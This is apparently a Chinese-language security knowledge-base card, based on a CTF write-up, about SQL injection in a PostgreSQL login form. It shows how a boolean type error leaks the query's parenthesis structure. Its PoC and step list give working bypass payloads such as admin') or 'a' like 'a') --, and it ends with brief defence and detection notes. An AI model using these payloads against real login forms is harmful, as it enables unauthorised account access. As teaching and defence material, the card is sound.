---
id: web-generic-sqli-postgresql-boolean-type-error-line-leak-parenthesis-closure
title: PostgreSQL 登录点布尔类型报错泄露原句：invalid input syntax for type boolean 回显 LINE 1 括号结构，用 admin') or 'a' like 'a') -- 闭合绕过
type: scenario
domain: web
path: web/generic/sqli
technique: postgresql-boolean-type-error-query-leak-parenthesis-closure
tags:
- sqli
- postgresql
- error-based
- parenthesis-closure
- like
- login-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1462
  verified_at: '2026-12-21T07:57:06+08:00'
  notes: 已对照原文全文核对（原文无图）：PostgreSQL 登录点的用户名注入、invalid input syntax for type boolean 报错与 LINE 1 括号片段、以及括号闭合加 like 恒真加行尾注释的绕过 payload 均与原文一致；卡内无靶站域名、flag 与作者信息。dedup 复核 new（related 5 为 PostgreSQL 其它报错/盲注/语法绕过卡，非同链），未用 force 合理。未验证点：未复跑。
url: /docs/web/generic/sqli/web-generic-sqli-postgresql-boolean-type-error-line-leak-parenthesis-closure/
draft: false
kb_aliases:
- PostgreSQL 布尔类型报错登录绕过
- invalid input syntax for type boolean
- PostgreSQL 报错泄露 SQL 原句
- 括号闭合 like 恒真
- postgres 登录注入 闭合括号
---

## 一句话结论

登录表单的 SQL 把用户名比较包在多余括号里（如 `WHERE (username = ('$u') AND password = ('$p'))`）时，直接提交 `username=admin' or 'a' like 'a` 会让 PostgreSQL 报 `ERROR: invalid input syntax for type boolean: "admin"`，并在 `LINE 1:` 后回显拼接后的原查询片段（含外层括号结构）；按报错显示的括号层次把引号与括号一并闭合，提交 `username=admin') or 'a' like 'a') -- `（`password=1`），`or 'a' like 'a'` 恒真令 WHERE 成立、`-- ` 注释掉后面的 password 条件，即可绕过登录。

## 原理

- **PostgreSQL 类型严格**：布尔上下文里被塞进字符串字面量作操作数时不隐式转换，而是报 `invalid input syntax for type boolean: "<字符串>"`——这个报错本身就说明输入已进入布尔表达式（可作为注入确认）。
- **报错回显原句**：PostgreSQL 默认错误输出带 `LINE 1: <出错语句原文>`，把拼接后的完整查询片段（引号、括号结构）吐给攻击者，等于免费获得闭合所需的上下文。
- **文章实例**：`username=admin' or 'a' like 'a&password=1` 触发

  ```text
  ERROR:  invalid input syntax for type boolean: "admin"
  LINE 1: SELECT * FROM users WHERE (username = ('admin' or 'a' like '...
  ```

  可见原句是 `WHERE (username = ('…') AND …)`——用户名比较外层多了一层括号，所以需要闭合到 `)` 这一层。
- **闭合与注释**：`admin') or 'a' like 'a') -- ` → `WHERE (username = ('admin') or 'a' like 'a') -- …`：`'a' like 'a'` 恒真，OR 令整个 WHERE 为真；`-- `（PostgreSQL 中 `--` 到行尾为注释）吃掉剩余条件。
- **为什么用 like**：`'a' like 'a'` 是与 `=` 等价的恒真比较（文章前几题在 `=` 被过滤时也用同一恒真式），此处直接沿用作造真式。

## 触发条件

- 后端数据库为 PostgreSQL；登录查询把用户名/密码拼进 SQL，且用户名比较外层带有括号（或其它会让简单 payload 报类型错的结构）。
- 数据库错误信息回显到响应（能读到 `invalid input syntax for type boolean` 与 `LINE 1:` 原句）。
- 攻击者能提交任意 username 参数。

## 利用步骤

1. 提交 `username=admin' or 'a' like 'a&password=1`：收到 `ERROR: invalid input syntax for type boolean: "admin"` 与 `LINE 1: SELECT * FROM users WHERE (username = ('admin' or 'a' like '...`——确认 PostgreSQL 注入点并读出括号结构。
2. 按显示的结构补齐闭合：用户名比较处补 `'` 与 `)`，恒真式后再补一个 `)` 闭合外层，并 `--` 注释余下部分。
3. 提交 `username=admin') or 'a' like 'a') -- &password=1` → 登录成功，拿到 flag（文章实测）。
4. 若报错未回显原句，改走布尔盲注差分确定闭合符。

## PoC

```text
# 1) 触发布尔类型报错，读 LINE 1 原句
username=admin' or 'a' like 'a&password=1
→ ERROR:  invalid input syntax for type boolean: "admin"
  LINE 1: SELECT * FROM users WHERE (username = ('admin' or 'a' like '...

# 2) 按括号结构闭合 + like 恒真 + -- 注释
username=admin') or 'a' like 'a') -- &password=1
```

## 变体与关联

- 同样的「按报错原句定闭合」思路适用于 MySQL 的 `You have an error in your SQL syntax ... near '…'`（文章在另一处登录题也先用它看原句）与 SQLite 的语法报错；若错误被泛化（如只回 `SQLite Database error please try again later.`），退回 [[web-generic-sqli-boolean-blind-parenthesis-closure-discovery]] 的盲注差分闭合。
- 相关卡：[[web-generic-sqli-boolean-blind-parenthesis-closure-discovery]]（盲注确定闭合符为 `')`）、[[web-generic-auth-login-query-or-and-precedence-missing-parens]]（缺括号 OR/AND 优先级绕过）、[[web-generic-sqli-like-operator-universal-password-sqlite]]（LIKE 万能密码）、[[web-generic-sqli-postgres-int-cast-error-array-agg-multirow]]（PostgreSQL 类型转换报错回显数据）。
- 若 `like` 也被过滤，可用 `or 1` 等恒真式（配合 `or 1 or` 优先级绕过类卡）。

## 检测与防御

- 防御：全量参数化查询/预编译；关闭数据库错误回显（统一错误页面、错误只写日志）。
- 检测：登录请求出现 `' or`、`like '`、`-- ` 等特征；响应中出现 PostgreSQL 报错文本（`invalid input syntax`、`LINE 1:`）。
